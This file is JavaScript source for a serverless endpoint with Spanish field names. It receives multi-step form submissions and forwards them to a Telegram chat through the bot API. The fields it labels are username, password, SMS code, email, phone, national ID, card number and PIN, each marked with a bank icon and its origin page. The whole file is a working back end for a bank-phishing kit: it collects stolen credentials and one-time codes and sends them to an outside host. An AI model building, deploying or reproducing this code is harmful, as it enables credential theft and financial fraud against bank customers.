const MAX_TEXT = 3800;

const ETIQUETAS = {
  usuario: "👤 Usuario",
  clave: "🔑 Clave",
  codigo_sms: "📩 Código SMS",
  email: "📧 Email",
  telefono: "📱 Teléfono",
  dni: "🪪 DNI",
  tarjeta: "💳 Tarjeta",
  pin: "🔢 PIN",
};
const esc = (v) =>
  String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" })[c]);

const json = (data, status = 200) =>
  new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json", "Cache-Control": "no-store" },
  });

// Etiqueta de origen: campo explícito o, en su defecto, host + ruta
function etiquetaPagina(payload) {
  const explicita = payload.pagina || payload.origen || payload.page;
  if (explicita) return String(explicita).toUpperCase().slice(0, 40);
  try {
    const u = new URL(payload.url || "");
    return (u.hostname + u.pathname).slice(0, 60);
  } catch {
    return "SIN ETIQUETA";
  }
}

// Aplana {paso1:{...}, paso2:{...}} en un solo objeto y normaliza alias
function aplanar(obj, out = {}) {
  for (const [k, v] of Object.entries(obj || {})) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "object" && !Array.isArray(v)) {
      aplanar(v, out);
      continue;
    }
    const key = k === "codigo" || k === "sms" ? "codigo_sms" : k;
    if (out[key] === undefined) out[key] = Array.isArray(v) ? v.join(", ") : v;
  }
  return out;
}

function armarTexto(payload) {
  const datos = aplanar(payload.fields);
  const respaldo = aplanar(payload.acumulado);
  for (const [k, v] of Object.entries(respaldo)) {
    if (datos[k] === undefined) datos[k] = v;
  }

  const meta = [];
  if (payload.source) meta.push(`🌐 ${esc(payload.source)}`);
  if (payload.step) meta.push(`➡️ ${esc(payload.step)}`);
  if (payload.completo) meta.push("✅ completo");

  const lineas = [];
  lineas.push(`🏦 <b>${esc(etiquetaPagina(payload))}</b>`);
  if (meta.length) lineas.push(meta.join(" · "));

  for (const [k, etiqueta] of Object.entries(ETIQUETAS)) {
    if (datos[k]) lineas.push(`${etiqueta}: <code>${esc(datos[k])}</code>`);
    delete datos[k];
  }
  for (const [k, v] of Object.entries(datos)) {
    if (k === "source" || k === "step" || k === "sessionId" || k === "pagina") continue;
    lineas.push(`${esc(k)}: <code>${esc(v)}</code>`);
  }

  if (lineas.length <= 1) return `🏦 <b>${esc(etiquetaPagina(payload))}</b>\n\n⚠️ Petición vacía`;

  let texto = lineas.join("\n");
  if (payload.sessionId) texto += `\n\n🆔 ${esc(payload.sessionId)}`;
  return texto.length > MAX_TEXT ? texto.slice(0, MAX_TEXT) + "\n…" : texto;
}

async function enviarTelegram(env, texto) {
  const res = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TG_CHAT_ID,
      text: texto,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  });

  if (!res.ok) {
    console.error("Telegram", res.status, await res.text().catch(() => ""));
    return false;
  }
  return true;
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    if (url.pathname !== "/api/submit") {
      return json({ ok: false, error: "Not found" }, 404);
    }

    if (request.method !== "POST") {
      return json({ ok: false, error: "Method not allowed" }, 405);
    }

    const token = env.TG_TOKEN || env.TELEGRAM_BOT_TOKEN;
    const chatId = env.TG_CHAT_ID || env.TELEGRAM_CHAT_ID;
    if (!token || !chatId) {
      return json({ ok: false, error: "Missing Telegram secrets" }, 500);
    }

    let payload;
    try {
      const crudo = await request.text();
      if (!crudo || crudo.length > 60000) throw new Error("body");
      payload = JSON.parse(crudo);
    } catch {
      return json({ ok: false, error: "Invalid JSON body" }, 400);
    }

    // Dedupe opcional si hay KV enlazado como env.KV
    if (env.KV && payload.eventId) {
      const clave = `ev:${payload.eventId}`;
      try {
        if (await env.KV.get(clave)) return json({ ok: true, duplicado: true });
        await env.KV.put(clave, "1", { expirationTtl: 3600 });
      } catch (e) {
        console.error("KV", e);
      }
    }

    const ok = await enviarTelegram(
      { TG_TOKEN: token, TG_CHAT_ID: chatId },
      armarTexto(payload)
    );

    return ok ? json({ ok: true }) : json({ ok: false, error: "Telegram API error" }, 502);
  },
};
